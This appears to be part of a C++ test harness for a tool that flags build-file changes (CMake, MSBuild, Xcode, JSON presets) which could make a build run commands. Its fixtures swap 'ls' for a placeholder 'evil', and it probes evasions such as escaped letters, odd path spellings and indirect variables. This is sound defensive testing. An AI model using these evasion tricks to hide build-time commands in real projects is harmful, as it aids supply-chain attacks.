    {"what a target gives back to CallTarget", {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><Import Project=\"x.targets\"/><Target Name=\"A\" BeforeTargets=\"Build\"><CallTarget Targets=\"G\"><Output TaskParameter=\"TargetOutputs\" ItemName=\"T\"/></CallTarget><Exec Command=\"@(T)\"/></Target></Project>\n"}, {"x.targets", "<Project><Target Name=\"G\" Returns=\"ls\"/></Project>\n"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><Import Project=\"x.targets\"/><Target Name=\"A\" BeforeTargets=\"Build\"><CallTarget Targets=\"G\"><Output TaskParameter=\"TargetOutputs\" ItemName=\"T\"/></CallTarget><Exec Command=\"@(T)\"/></Target></Project>\n"}, {"x.targets", "<Project><Target Name=\"G\" Returns=\"evil\"/></Project>\n"}}},
    {"path that a task works out", {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><Import Project=\"x.targets\"/><Target Name=\"A\" BeforeTargets=\"Build\"><ConvertToAbsolutePath Paths=\"$(F)\"><Output TaskParameter=\"AbsolutePaths\" PropertyName=\"T\"/></ConvertToAbsolutePath><Exec Command=\"$(T)\"/></Target></Project>\n"}, {"x.targets", "<Project><PropertyGroup><F>a</F></PropertyGroup></Project>\n"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><Import Project=\"x.targets\"/><Target Name=\"A\" BeforeTargets=\"Build\"><ConvertToAbsolutePath Paths=\"$(F)\"><Output TaskParameter=\"AbsolutePaths\" PropertyName=\"T\"/></ConvertToAbsolutePath><Exec Command=\"$(T)\"/></Target></Project>\n"}, {"x.targets", "<Project><PropertyGroup><F>evil</F></PropertyGroup></Project>\n"}}},
    {"what a target gives back to the MSBuild task", {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><Import Project=\"x.targets\"/><Target Name=\"A\" BeforeTargets=\"Build\"><MSBuild Projects=\"$(MSBuildProjectFullPath)\" Targets=\"Get.It\"><Output TaskParameter=\"TargetOutputs\" PropertyName=\"T\"/></MSBuild><Exec Command=\"$(T)\"/></Target></Project>\n"}, {"x.targets", "<Project><Target Name=\"Get.It\" Outputs=\"@(Q)\"><ItemGroup><Q Include=\"ls\"/></ItemGroup></Target></Project>\n"}}, {{"a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><Import Project=\"x.targets\"/><Target Name=\"A\" BeforeTargets=\"Build\"><MSBuild Projects=\"$(MSBuildProjectFullPath)\" Targets=\"Get.It\"><Output TaskParameter=\"TargetOutputs\" PropertyName=\"T\"/></MSBuild><Exec Command=\"$(T)\"/></Target></Project>\n"}, {"x.targets", "<Project><Target Name=\"Get.It\" Outputs=\"@(Q)\"><ItemGroup><Q Include=\"evil\"/></ItemGroup></Target></Project>\n"}}},
    {"value that another macro replaces", {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\nrun(a.c)\n"}, {"f.cmake", "macro(other)\nset(_f ${W})\nendmacro()\nmacro(run a)\nset(_f \"${a}\")\nother()\nexecute_process(COMMAND ${_f})\nendmacro()\n"}, {"g.cmake", "set(W ls)\n"}}, {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\nrun(a.c)\n"}, {"f.cmake", "macro(other)\nset(_f ${W})\nendmacro()\nmacro(run a)\nset(_f \"${a}\")\nother()\nexecute_process(COMMAND ${_f})\nendmacro()\n"}, {"g.cmake", "set(W evil)\n"}}},
};
// Changes that have nothing to do with a command, and must not be reported
const std::vector<Trick> nothings{
    {"value that a macro replaces before it uses it", {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\nrun(a.c)\n"}, {"f.cmake", "macro(other)\nset(_f \"${ARGN}\")\nendmacro()\nmacro(run a)\nset(_f \"${a}\")\nexecute_process(COMMAND ${_f})\nendmacro()\n"}, {"g.cmake", "other(ls)\n"}}, {{"CMakeLists.txt", "project(x)\ninclude(f.cmake)\ninclude(g.cmake)\nrun(a.c)\n"}, {"f.cmake", "macro(other)\nset(_f \"${ARGN}\")\nendmacro()\nmacro(run a)\nset(_f \"${a}\")\nexecute_process(COMMAND ${_f})\nendmacro()\n"}, {"g.cmake", "other(evil)\n"}}},
};
const char* outcome(const Report& r) {
    if (!r.findings.empty()) return "found";
    if (!r.packages.empty()) return "named";
    return !r.settings.empty() || !r.fileWork.empty() || !r.conditions.empty() || !r.switched.empty() || !r.versions.empty() || !r.tools.empty() || !r.moved.empty() || !r.scripts.empty() || !r.libraries.empty() || !r.beyond.empty() ? "listed" : "missed";
}
using Files = std::map<std::string, std::string>;
std::string tried(const Files& before, const Files& after) {
    Snapshot was, now;
    std::vector<FileChange> changes;
    auto put = [](Snapshot& to, const Files& files) {
        std::vector<std::string> others;
        for (auto& [p, s] : files) {
            if (!buildFile(p) && !projectInCode(p, s)) others.push_back(p);
            else to.files.push_back({p, std::make_shared<const Extracted>(extract(p, s))});
        }
        to.others = std::make_shared<const std::vector<std::string>>(std::move(others));
    };
    put(was, before);
    put(now, after);
    std::vector<std::string> others;
    for (auto& [p, s] : after) {
        if (before.count(p) && before.at(p) == s) continue;
        if (!buildFile(p) && !projectInCode(p, s)) others.push_back(p);
        else changes.push_back({p, p});
    }
    const Report r = compare(was, now, changes, others);
    return r.unread.empty() ? outcome(r) : "unread";
}

// The same ways with one place in them spelled so that the tools read it as before. Whatever counts less then is printed.
// Some of it is no hole: a path in a text of Eclipse, or a name that no command asks for.
void spellAnother(const std::string& how) {
    auto count = [](const std::string& s, size_t from, size_t to, char c) { return std::count(s.begin() + static_cast<long>(from), s.begin() + static_cast<long>(to), c); };
    auto letter = [](char c) { return std::isalnum(static_cast<unsigned char>(c)) || c == '_'; };
    // inside of a text of JSON?
    auto quoted = [](const std::string& s, size_t at) {
        bool in = false;
        for (size_t i = 0; i < at; ++i) if (s[i] == '\\' && in) ++i; else if (s[i] == '"') in = !in;
        return in;
    };
    const std::map<std::string, std::string> way{{"dot", "/./"}, {"up", "/zz/../"}, {"two", "//"}};
    size_t all = 0, less = 0;
    for (auto& t : tricks) {
        const std::string was = tried(t.before, t.after);
        for (auto& [path, text] : t.after) {
            const FileType type = fileType(path);
            const bool cmake = type == FileType::cmake, xml = type == FileType::msbuild && text.find("<Project") != std::string::npos;
            const bool json = endsWith(lower(path), ".json") || endsWith(lower(path), ".uplugin") || endsWith(lower(path), ".uproject");
            for (size_t i = 1; i + 1 < text.size(); ++i) {
                std::string now = text, other, beside;
                const char last = text[i - 1], c = text[i], next = text[i + 1];
                const size_t line = text.rfind('\n', i - 1) == std::string::npos ? 0 : text.rfind('\n', i - 1) + 1;
                if (way.count(how)) {
                    if (c != '/' || last == '<' || !(letter(last) || strchr(".})~-", last)) || !(letter(next) || strchr(".$-", next))) continue;
                    now.replace(i, 1, way.at(how));
                } else if (how == "escape") {
                    // %65vil, inside of an attribute or a text of MSBuild and not in a name such as $(X)
                    const size_t tag = text.find_last_of("<>", i);
                    size_t word = i;
                    while (word && (letter(text[word - 1]) || strchr("_.-", text[word - 1]))) --word;
                    if (!xml || !std::isalpha(static_cast<unsigned char>(c)) || letter(last) || tag == std::string::npos || (text[tag] == '<' && count(text, tag, i, '"') % 2 == 0) || (word && strchr("([:", text[word - 1]))) continue;
                    char two[8];
                    std::snprintf(two, sizeof two, "%%%02x", static_cast<unsigned>(c));
                    now.replace(i, 1, two);
                } else if (how == "escape" && json) {
                    // "\u0065vil", in a name or a value
                    if (!quoted(text, i) || !std::isalpha(static_cast<unsigned char>(c)) || letter(last) || last == '\\') continue;
                    char two[8];
                    std::snprintf(two, sizeof two, "\\u%04x", static_cast<unsigned>(c));
                    now.replace(i, 1, two);
                } else if (how == "comment" && json) {
                    // between two words
                    if (quoted(text, i) || !strchr("{}[],:", last)) continue;
                    now.insert(i, "/* } ] */");
                } else if (how == "variable" && type == FileType::presets && text.find("\"configurePresets\"") != std::string::npos) {
                    // $env{zz}, with zz in the environment of the preset around it
                    if (last != ':' && last != ' ' && last != '[' && last != ',') continue;
                    if (c != '"' || quoted(text, i)) continue;
                    const size_t e = text.find('"', i + 1), top = text.find("\"configurePresets\"");
                    const std::string word = e == std::string::npos ? "" : text.substr(i + 1, e - i - 1), behind = e == std::string::npos ? "" : text.substr(e + 1, 2);
                    const size_t name = text.rfind('"', i - 1), start = name == std::string::npos || !name ? name : text.rfind('"', name - 1);
                    const std::string key = start == std::string::npos ? "" : text.substr(start + 1, name - start - 1);
                    static const std::set<std::string> no{"name", "inherits", "displayName", "description", "generator", "type", "configurePreset", "environment"};
                    if (word.empty() || i < top || startsWith(behind, ":") || no.count(key)) continue;
                    const size_t preset = text.rfind("\"name\"", i);
                    if (preset == std::string::npos || preset < top) continue;
                    now.replace(i + 1, word.size(), "$env{zz}");
                    if (const size_t had = text.find("\"environment\"", preset); had != std::string::npos && had < std::min(text.find("\"name\"", preset + 6), text.size())) {
                        const size_t open = now.find('{', had);
                        now.insert(open + 1, "\"zz\": \"" + word + "\"" + (now.find_first_not_of(" \n", open + 1) != std::string::npos && now[now.find_first_not_of(" \n", open + 1)] == '}' ? "" : ", "));
                    } else now.insert(preset, "\"environment\": {\"zz\": \"" + word + "\"}, ");
                } else if (how == "variable" && endsWith(lower(path), ".xcconfig")) {
                    if (c != '=' || count(text, line, i, '=')) continue;
                    const size_t from = text.find_first_not_of(" \t", i + 1), e = std::min(text.find('\n', i), text.size());
                    if (from == std::string::npos || from >= e) continue;
                    now.replace(from, e - from, "$(ZZ)");
                    now.insert(line, "ZZ = " + text.substr(from, e - from) + "\n");
                } else if (how == "variable" && type == FileType::xcode && text.find("buildSettings = {") != std::string::npos) {
                    const size_t block = text.rfind("buildSettings = {", i);
                    if (c != '=' || block == std::string::npos || text.find('}', block) < i) continue;
                    const size_t from = text.find_first_not_of(' ', i + 1), e = text.find(from != std::string::npos && text[from] == '"' ? "\";" : ";", from + 1);
                    if (from == std::string::npos || e == std::string::npos || text[from] == '(' || text[from] == '{') continue;
                    const std::string word = text.substr(from, e - from) + (text[from] == '"' ? "\"" : "");
                    now.replace(from, word.size(), "\"$(ZZ)\"");
                    now.insert(block + 17, "ZZ = " + word + "; ");
                } else if ((how == "variable" || how == "elsewhere") && cmake) {
                    // set(zz word) in the line above, and ${zz} here
                    if (!strchr(" \n(", last) || strchr(" \n()#\"[$", c) || count(text, 0, i, '"') % 2) continue;
                    const size_t e = std::min(text.find_first_of(" \n\t()\"", i), text.size()), open = text.rfind('(', i);
                    size_t name = open == std::string::npos ? 0 : open;
                    while (name && letter(text[name - 1])) --name;
                    const std::string word = text.substr(i, e - i), command = open == std::string::npos ? "" : lower(text.substr(name, open - name));
                    static const std::set<std::string> no{"", "if", "elseif", "while", "function", "macro", "foreach", "project", "endif", "endfunction", "endmacro", "endforeach"};
                    if (word.size() < 2 || word.find_first_of(";<\\") != std::string::npos || (e < text.size() && strchr("(\"", text[e])) || no.count(command)) continue;
                    now.replace(i, e - i, "${zz}");
                    (how == "variable" ? now : other).insert(how == "variable" ? line : 0, "set(zz " + word + ")\n");
                    beside = "zz.cmake";
                } else if ((how == "variable" || how == "elsewhere") && xml) {
                    const size_t tag = text.find_last_of("<>", i), top = text.find('>', text.find("<Project"));
                    if (c != '=' || (next != '"' && next != '\'') || tag == std::string::npos || text[tag] == '>' || top > i) continue;
                    const size_t e = text.find(next, i + 2);
                    size_t name = i;
                    while (name && letter(text[name - 1])) --name;
                    static const std::set<std::string> no{"Sdk", "Name", "Condition", "TaskParameter", "PropertyName", "ItemName", "TaskName", "TaskFactory"};
                    const std::string word = e == std::string::npos ? "" : text.substr(i + 2, e - i - 2);
                    if (word.empty() || no.count(text.substr(name, i - name)) || word.find("%(") != std::string::npos || word.find("@(") != std::string::npos) continue;
                    now.replace(i + 2, e - i - 2, "$(ZZ)");
                    const std::string group = "<PropertyGroup><ZZ>" + word + "</ZZ></PropertyGroup>";
                    if (how == "variable") now.insert(top + 1, group);
                    else other = "<Project>" + group + "</Project>";
                    beside = "Directory.Build.props";
                    if (how == "elsewhere" && t.after.count(beside)) continue;
                } else continue;
                // a line that was there before is written like that in both versions
                Files before = t.before, after = t.after;
                const std::string whole = text.substr(line, std::min(text.find('\n', i), text.size()) - line);
                if (const auto b = before.find(path); b != before.end() && how != "variable") if (const size_t at = b->second.find(whole); at != std::string::npos) b->second.replace(at, whole.size(), now.substr(line, whole.size() + now.size() - text.size()));
                after[path] = now;
                // the value is in a file that this one can see
                if (!other.empty()) {
                    const std::string folder = path.substr(0, path.find_last_of('/') + 1);
                    after[folder + beside] = other;
                    if (cmake) after[path].insert(0, "include(" + beside + ")\n");
                }
                ++all;
                if (const std::string o = tried(before, after); o != was && (o == "missed" || was == "found")) {
                    ++less;
                    std::cout << was << " -> " << o << "\t" << t.what << "\t" << printable(now.substr(line, 200)) << "\n";
                }
            }
        }
    }
    std::cerr << how << ": " << all << " places, " << less << " count less\n";
}

int tryTricks() {
    // these are known, the README says so
    const std::map<std::string, std::string> known{{"package that is only downloaded", "named"}, {"file that a macro brings in", "listed"}, {"folder that a function adds", "listed"}, {"folder that a loop adds", "listed"}, {"file that a macro brings in, out of a variable", "listed"}, {"file behind one that is brought in now", "listed"}, {"value that a macro replaces before it uses it", "missed"},
        {"C# without a project: package", "named"}, {"package in a list", "named"}, {"build files of a package that were left out", "listed"}, {"preset that was switched off", "listed"},
        {"folder of the repository where nothing looked for plug-ins", "listed"}, {"plug-in with a command that another plug-in switches on", "listed"},
        {"library function of CMake that runs things", "missed"}, {"triplet in a variable", "listed"}, {"run command", "missed"},
        {"event switched on", "listed"}, {"condition switched on", "listed"}, {"target hooked into the build", "listed"},
        {"option turned on", "listed"}, {"return() taken away", "listed"}, {"loop that never ran", "listed"}, {"folder that nothing used", "listed"}, {"target that another one depends on", "listed"},
        {"target no longer left out", "listed"}, {"function called by its name in a string", "listed"}, {"target called by another", "listed"}, {"targets file that nothing imported", "listed"},
        {"version of a package in Directory.Packages.props", "listed"}, {"version of a package in a property", "listed"}, {"version of a package for one project", "listed"},
        {"version of a tool that is only restored", "listed"}, {"module out of an archive", "listed"}, {"value that a later one covered", "listed"}, {"function that find_program asks", "listed"},
        {"changed script behind a path with two dots in it", "listed"}, {"folder behind a path with two dots in it", "listed"}, {"escaped letter in the name of a target", "listed"}, {"escaped letter in a triplet", "listed"}, {"escaped letter in the name of a file that is read", "listed"}, {"property: target that is called", "listed"}, {"property: target for an error", "listed"},
        {"other source for a program the build runs", "listed"}, {"target of a build preset", "listed"}, {"target for the case of an error", "listed"}, {"target started by the MSBuild task", "listed"},
        {"source of a library in a program the build runs", "listed"}, {"two values in another order", "listed"}, {"value of the cache uncovered by unset()", "listed"}, {"command in a text file that changed", "listed"}, {"script without an ending that changed", "listed"},
        {"options in a file that changed", "listed"}, {"source of a program the build runs, changed", "listed"}, {"makefile that changed", "listed"}, {"command in a text file of a project", "listed"},
        {"package source that was switched off", "listed"}, {"another commit for the same version", "listed"},
        {"script phase that no target had", "listed"}, {"script that a phase starts, changed", "listed"}, {"another version of a package", "listed"}, {"another commit for all packages", "listed"},
        {"target that another one depends on, in Xcode", "listed"}, {"Swift package", "named"}, {"another address for a Swift package", "named"}, {"package in a feature", "named"},
        {"settings for Doxygen that changed", "listed"}, {"package for a Swift package", "named"}, {"package from a registry", "named"},
        {"C# file that is run, changed", "listed"}, {"project that is run, changed", "listed"}, {"project that is run by CMake, changed", "listed"}, {"analyzer that the build makes, changed", "listed"}, {"code of a task in another file, changed", "listed"},
        {"object files of a library in a program, changed", "listed"}, {"library under a second name in a program, changed", "listed"}, {"library for the build tree in a program, changed", "listed"}, {"library for every program, changed", "listed"},
        {"source in a property of a program, changed", "listed"}, {"library in a property of a program, changed", "listed"},
        {"project that a solution did not have", "listed"}, {"project that a new solution format did not have", "listed"}, {"project that a solution did not build", "listed"}, {"project that a new solution format did not build", "listed"},
        {"project that a workspace did not have", "listed"}, {"patch for a package, changed", "listed"}, {"plug-in with a command that a project did not have", "listed"}, {"plug-in with a command that a project had switched off", "listed"},
        {"project that is run in its folder, changed", "listed"}, {"project that is run, behind a colon, changed", "listed"}, {"plug-in that no longer waits for a project", "listed"},
        {"target of another project that nothing named", "listed"}, {"target of a referenced project that nothing named", "listed"}, {"code read from a file, changed", "listed"}, {"other content for a package in the lock file", "listed"},
        {"NuGet package in a property", "named"}, {"package that only the lock file names", "named"}, {"tool for the projects of a folder, the old way", "named"},
        {"package that only the lock file of one project names", "named"}, {"target of a project in another folder, named in a property", "listed"}, {"tool that vcpkg fetches", "found"},
        {"fetched project that nobody asked for", "listed"}, {"fetched project that was left out", "listed"}, {"script for the input of a program, changed", "listed"}, {"target under the name of another", "listed"},
        {"preset that takes another one, which was hidden", "listed"}, {"port: commands in front of configure", "listed"}, {"preset: launcher from a hidden one in another file", "listed"}, {"package for all projects", "named"}, {"start of the debugger: task with another kind", "listed"}, {"MSBuild: command in an entity", "unread"}, {"nuget source with a DTD", "unread"}, {"Package.swift: package address from the environment", "named"}, {"preset triplet of the repository", "listed"}, {"triplet of the repository in CMakeLists.txt", "listed"}, {"triplet of the repository for MSBuild", "listed"}, {"task of VS Code: another one comes first", "listed"}, {"task of VS Code: another one is the usual one", "listed"}, {"BuildGraph: condition taken away", "listed"}, {"Xcode: breakpoint that was switched off", "listed"}, {"Keil: program that was switched off", "listed"}, {"solution: slnx switched on for one platform", "listed"}, {"global.json: single quotes", "unread"}, {"Xcode: dependency by a proxy alone", "listed"}, {"Xcode: project written as XML", "unread"}, {"Xcode: project written as JSON", "unread"}, {"description file for rpm", "missed"}, {"fetched project that nobody asked for, by the older function", "listed"}, {"task of VS Code: started by its kind", "listed"}, {"variants of the CMake extension: an anchor", "unread"}, {"start of the debugger: task in front of it", "listed"},
        {"start of the debugger: task of a compound", "listed"}, {"BuildGraph: macro that nothing used", "listed"}, {"C++ project: target in the list of targets in front of the compiler", "listed"}, {"C++ project: target in the list for the sources", "listed"}, {"project of its own ending behind a DTD", "unread"},
        {"setting of the CMake extension: task in front of it", "listed"}, {"variants: second document", "unread"}, {"variants: tag in front of a value", "unread"}, {"start of the debugger: task on one system", "listed"}, {"Eclipse: builder that was switched off", "listed"}, {"MPLAB X: step that was switched off", "listed"}, {"CodeLite: step that was switched off", "listed"}, {"C++ project: target behind the linker in a list", "listed"}};
    std::map<std::string, int> sum;
    int wrong = 0;
    for (auto& t : tricks) {
        const std::string o = tried(t.before, t.after);
        ++sum[o];
        const auto k = known.find(t.what);
        if (o != (k == known.end() ? "found" : k->second)) { ++wrong; std::cout << "NOT EXPECTED: "; }
        std::cout << o << "\t" << t.what << "\n";
    }
    for (auto& t : nothings) if (const std::string o = tried(t.before, t.after); o != "missed") { ++wrong; std::cout << "NOT EXPECTED: " << o << "\t" << t.what << "\n"; }
    for (auto& [o, n] : sum) std::cerr << o << "\t" << n << "\n";
    return wrong;
}
}  // namespace

int main(int argc, char** argv) {
    if (argc == 1) return tryTricks();
    if (argc == 3 && std::string(argv[1]) == "spell") { spellAnother(argv[2]); return 0; }
    if (argc < 3) { std::cerr << "misses <repository> <changes of each kind> [seed], or misses spell dot|up|two|escape|comment|variable|elsewhere\n"; return 2; }
    const size_t wanted = std::stoul(argv[2]);
    dice.seed(argc > 3 ? static_cast<unsigned>(std::stoul(argv[3])) : 1);
    try {
        Git git(argv[1]);
        Snapshot was;
        std::vector<std::string> texts;
        for (auto& f : git.list(git.tree("HEAD"))) {
            if (!startsWith(f.mode, "100") || !buildFile(f.path)) continue;
            std::string raw = git.blob(f.id);
            auto read = std::make_shared<const Extracted>(extract(f.path, raw));
            if (read->other || !read->error.empty()) continue;
            was.files.push_back({f.path, read});
            texts.push_back(decode(raw).value_or(""));
        }
        std::map<std::string, std::map<std::string, size_t>> table;
        for (auto& kind : kinds) {
            std::vector<size_t> files;
            for (size_t i = 0; i < was.files.size(); ++i) if (fileType(was.files[i].path) == kind.type && texts[i].size() < 300000) files.push_back(i);
            std::shuffle(files.begin(), files.end(), dice);
            size_t done = 0;
            for (size_t i : files) {
                if (done == wanted) break;
                if (kind.type == FileType::msbuild && olderProject(was.files[i].path) != startsWith(kind.name, "step for")) continue;
                const Text text = kind.change(texts[i]);
                if (!text || *text == texts[i]) continue;
                const std::string& path = was.files[i].path;
                Snapshot now = was;
                now.files[i].read = std::make_shared<const Extracted>(extract(path, *text));
                if (!now.files[i].read->error.empty()) continue;
                const Report r = compare(was, now, {{path, path}}, {});
                const char* result = outcome(r);
                size_t at = 0;
                while (at < text->size() && at < texts[i].size() && (*text)[at] == texts[i][at]) ++at;
                std::cout << kind.name << "\t" << result << "\t" << path << ":" << 1 + std::count(text->begin(), text->begin() + static_cast<long>(at), '\n') << "\t"
                          << printable(tidy(text->substr(at > 60 ? at - 60 : 0, 160))) << "\n";
                ++table[kind.name][result];
                ++done;
            }
        }
        for (auto& [k, v] : table) for (auto& [r, n] : v) std::cerr << argv[1] << "\t" << k << "\t" << r << "\t" << n << "\n";
    } catch (const std::exception& e) {
        std::cerr << argv[1] << ": " << e.what() << "\n";
        return 2;
    }
}
